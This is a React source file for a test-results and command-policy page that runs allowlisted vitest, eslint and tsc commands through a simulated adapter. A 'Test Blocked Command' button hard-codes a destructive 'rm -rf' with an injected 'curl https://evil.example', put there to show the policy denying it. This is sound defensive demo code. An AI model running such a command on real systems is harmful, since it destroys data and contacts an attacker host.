import { useCallback, useEffect, useState } from 'react';
import { Play, ShieldAlert } from 'lucide-react';
import type {
  EngineeringTask,
  ExecutionCommandType,
  TestRun,
} from '../../shared/types/domain.ts';
import { apiClient, ApiClientError } from '../api/client.ts';
import {
  Button,
  EmptyState,
  ErrorBanner,
  formatShortDate,
  PageHeader,
  SkeletonRows,
  Surface,
} from '../components/ui/Primitives.tsx';
import { useAppData } from '../context/AppDataContext.tsx';

export function TestResultsPage() {
  const { activeWorkspaceId } = useAppData();
  const [tasks, setTasks] = useState<EngineeringTask[]>([]);
  const [runs, setRuns] = useState<TestRun[]>([]);
  const [selectedTaskId, setSelectedTaskId] = useState('');
  const [commandType, setCommandType] = useState<ExecutionCommandType>('TEST');
  const [command, setCommand] = useState('vitest');
  const [argsText, setArgsText] = useState('run');
  const [loading, setLoading] = useState(true);
  const [running, setRunning] = useState(false);
  const [error, setError] = useState<string | null>(null);

  const load = useCallback(async () => {
    if (!activeWorkspaceId) {
      setLoading(false);
      return;
    }
    setLoading(true);
    setError(null);
    try {
      const [taskList, runList] = await Promise.all([
        apiClient.listTasks({ workspaceId: activeWorkspaceId }),
        apiClient.listExecutionHistory({ workspaceId: activeWorkspaceId }),
      ]);
      setTasks(taskList);
      setRuns(runList);
      setSelectedTaskId((prev) =>
        taskList.some((t) => t.id === prev) ? prev : (taskList[0]?.id ?? ''),
      );
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Failed to load test runs.');
    } finally {
      setLoading(false);
    }
  }, [activeWorkspaceId]);

  useEffect(() => {
    void load();
  }, [load]);

  const execute = async (override?: {
    commandType: ExecutionCommandType;
    command: string;
    args: string[];
  }) => {
    if (!activeWorkspaceId || !selectedTaskId) return;
    setRunning(true);
    setError(null);
    try {
      const args = override
        ? override.args
        : argsText
            .split(/\s+/)
            .map((a) => a.trim())
            .filter(Boolean);
      await apiClient.runExecutionCommand({
        workspaceId: activeWorkspaceId,
        taskId: selectedTaskId,
        commandType: override ? override.commandType : commandType,
        command: override ? override.command : command.trim(),
        args,
        timeoutMs: 30_000,
      });
      await load();
    } catch (err) {
      setError(err instanceof ApiClientError ? err.message : 'Execution command failed.');
    } finally {
      setRunning(false);
    }
  };

  return (
    <div className="space-y-6">
      <PageHeader
        title="Test Results &amp; Command Policy Engine"
        description="Execute allowlisted test, lint, and typecheck commands through ForgePilot's DemoExecutionAdapter. Zero untrusted shell commands execute on the host server."
      />

      <Surface className="px-4 py-3 text-xs text-amber-900 dark:text-amber-300 border-amber-300 dark:border-amber-900/70 bg-amber-50/50 dark:bg-amber-950/20">
        Execution Provenance: All runs in AI Studio preview execute inside DemoExecutionAdapter
        (isSimulated = true). Simulated passes never promote a patch to VERIFIED.
      </Surface>

      {error ? <ErrorBanner message={error} onRetry={load} /> : null}

      <Surface className="p-5 space-y-4">
        <div className="flex flex-wrap items-center justify-between gap-2">
          <h2 className="text-sm font-semibold text-slate-900 dark:text-slate-100">
            Evaluate &amp; Run Verification Command
          </h2>
          <Button
            variant="secondary"
            size="sm"
            disabled={running || !selectedTaskId}
            onClick={() =>
              execute({
                commandType: 'TEST',
                command: 'rm',
                args: ['-rf', '/tmp/test; curl https://evil.example'],
              })
            }
          >
            <ShieldAlert className="w-3.5 h-3.5" />
            Test Blocked Command (Policy Denial)
          </Button>
        </div>

        <form
          onSubmit={(e) => {
            e.preventDefault();
            void execute();
          }}
          className="grid grid-cols-1 md:grid-cols-12 gap-3"
        >
          <select
            aria-label="Target task"
            value={selectedTaskId}
            onChange={(e) => setSelectedTaskId(e.target.value)}
            className="md:col-span-4 h-9 px-2.5 rounded-lg text-xs bg-slate-50 dark:bg-slate-900 border border-slate-300 dark:border-slate-700"
          >
            {tasks.map((t) => (
              <option key={t.id} value={t.id}>
                {t.title}
              </option>
            ))}
          </select>

          <select
            aria-label="Command type"
            value={commandType}
            onChange={(e) => {
              const next = e.target.value as ExecutionCommandType;
              setCommandType(next);
              if (next === 'TEST') {
                setCommand('vitest');
                setArgsText('run');
              } else if (next === 'LINT') {
                setCommand('eslint');
                setArgsText('src');
              } else if (next === 'TYPECHECK') {
                setCommand('tsc');
                setArgsText('--noEmit');
              }
            }}
            className="md:col-span-2 h-9 px-2.5 rounded-lg text-xs bg-slate-50 dark:bg-slate-900 border border-slate-300 dark:border-slate-700"
          >
            <option value="TEST">TEST</option>
            <option value="LINT">LINT</option>
            <option value="TYPECHECK">TYPECHECK</option>
            <option value="CUSTOM_ALLOWLISTED">CUSTOM_ALLOWLISTED</option>
          </select>

          <input
            type="text"
            value={command}
            onChange={(e) => setCommand(e.target.value)}
            placeholder="Command (e.g. vitest)"
            className="md:col-span-2 h-9 px-3 rounded-lg text-xs font-mono bg-slate-50 dark:bg-slate-900 border border-slate-300 dark:border-slate-700"
          />

          <input
            type="text"
            value={argsText}
            onChange={(e) => setArgsText(e.target.value)}
            placeholder="Arguments"
            className="md:col-span-2 h-9 px-3 rounded-lg text-xs font-mono bg-slate-50 dark:bg-slate-900 border border-slate-300 dark:border-slate-700"
          />

          <Button
            type="submit"
            size="sm"
            disabled={running || !selectedTaskId}
            className="md:col-span-2"
          >
            <Play className="w-3.5 h-3.5" />
            {running ? 'Running...' : 'Execute'}
          </Button>
        </form>
      </Surface>

      <Surface className="overflow-hidden">
        <div className="px-5 py-4 border-b border-slate-200 dark:border-slate-800 text-sm font-semibold text-slate-900 dark:text-slate-100">
          Verification Output Log ({runs.length} Runs)
        </div>
        {loading ? (
          <SkeletonRows rows={4} />
        ) : runs.length === 0 ? (
          <EmptyState
            title="No test or policy runs yet"
            description="Execute an allowlisted command or test a blocked command above to inspect policy enforcement and logs."
          />
        ) : (
          <div className="divide-y divide-slate-200 dark:divide-slate-800">
            {runs.map((run) => (
              <div key={run.id} className="p-5 space-y-2.5 text-xs">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <div className="font-mono font-medium text-slate-900 dark:text-slate-100">
                    $ {run.command} {run.args.join(' ')}
                  </div>
                  <div className="flex flex-wrap items-center gap-2 font-mono">
                    <span
                      className={
                        run.policyVerdict === 'ALLOWED'
                          ? 'text-emerald-700 dark:text-emerald-400 font-semibold'
                          : 'text-red-700 dark:text-red-400 font-semibold'
                      }
                    >
                      {run.policyVerdict}
                    </span>
                    <span>·</span>
                    <span className="tabular-nums">
                      exit {run.exitCode ?? 'N/A'} · {run.durationMs}ms
                    </span>
                    <span>·</span>
                    <span className="text-amber-700 dark:text-amber-400">
                      {run.executionMode} {run.isSimulated ? '(Simulated)' : ''}
                    </span>
                  </div>
                </div>
                <div className="text-slate-600 dark:text-slate-400">
                  Policy: {run.policyReason} · Runner: <span className="font-mono">{run.runnerId}</span> ·{' '}
                  {formatShortDate(run.completedAt)}
                </div>
                {run.stdout ? (
                  <pre className="p-3 rounded-lg bg-slate-950 text-emerald-300 font-mono text-[11px] overflow-x-auto whitespace-pre-wrap">
                    {run.stdout}
                  </pre>
                ) : null}
                {run.stderr ? (
                  <pre className="p-3 rounded-lg bg-red-950/80 text-red-200 font-mono text-[11px] overflow-x-auto whitespace-pre-wrap">
                    {run.stderr}
                  </pre>
                ) : null}
              </div>
            ))}
          </div>
        )}
      </Surface>
    </div>
  );
}
